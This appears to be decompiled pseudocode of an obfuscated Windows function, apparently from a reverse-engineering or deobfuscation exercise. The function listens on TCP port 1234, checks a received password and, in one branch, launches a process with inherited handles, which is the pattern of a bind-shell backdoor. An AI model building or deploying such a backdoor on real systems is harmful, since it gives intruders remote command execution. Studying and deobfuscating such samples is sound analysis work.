extern char g_4a2164;
extern char g_4a2168;
extern char g_4a217c;
extern char g_4a218c;
extern char g_4a65b2;

void VM_1()
{
    unsigned int v0;  // [bp-0x304]
    unsigned int *v1;  // [bp-0x2fc]
    char v2;  // [bp-0x2cc]
    char v3;  // [bp-0x284]
    char v4;  // [bp-0x274]
    char v5;  // [bp-0x264]
    char v6;  // [bp-0xd4]
    unsigned int *v8;  // eax
    unsigned int *v9;  // eax
    unsigned int *v10;  // esi
    unsigned int v11;  // eax

    WSAStartup(514, &v5);
    v8 = WSASocketA(2, 1, 6, NULL, 0, 0);
    htons(1234);
    htonl(0);
    bind(v8, &v4, 16);
    listen(v8, 1);
    v9 = accept(v8, &v4, NULL);
    v10 = v9;
    memset(&v6, NULL, 0xc8);
    recv(v10, &v6, 200, 0);
    v11 = strcmp(&v6, &g_4a2164);
    v1 = v10;
    v0 = v11;
    if (~(__ROL__(*((int *)(0xa0000 + (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-772, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & 4698100 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-772, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & 4558222))) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-772, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6) & 4698100 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-772, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | 0x200000)) >> 6)) & 4558222), 2) - 1) + 1329133521 != 4875698)
    {
        send(v1, &g_4a217c, 13, 0);
        CreateProcessA(NULL, &g_4a218c, NULL, NULL, 1, 0, NULL, NULL, &v2, &v3);
    }
    else
    {
        send(v1, &g_4a2168, 16, 0);
        closesocket(v1);
    }
    security_check_cookie(3141592654);
    return;
}
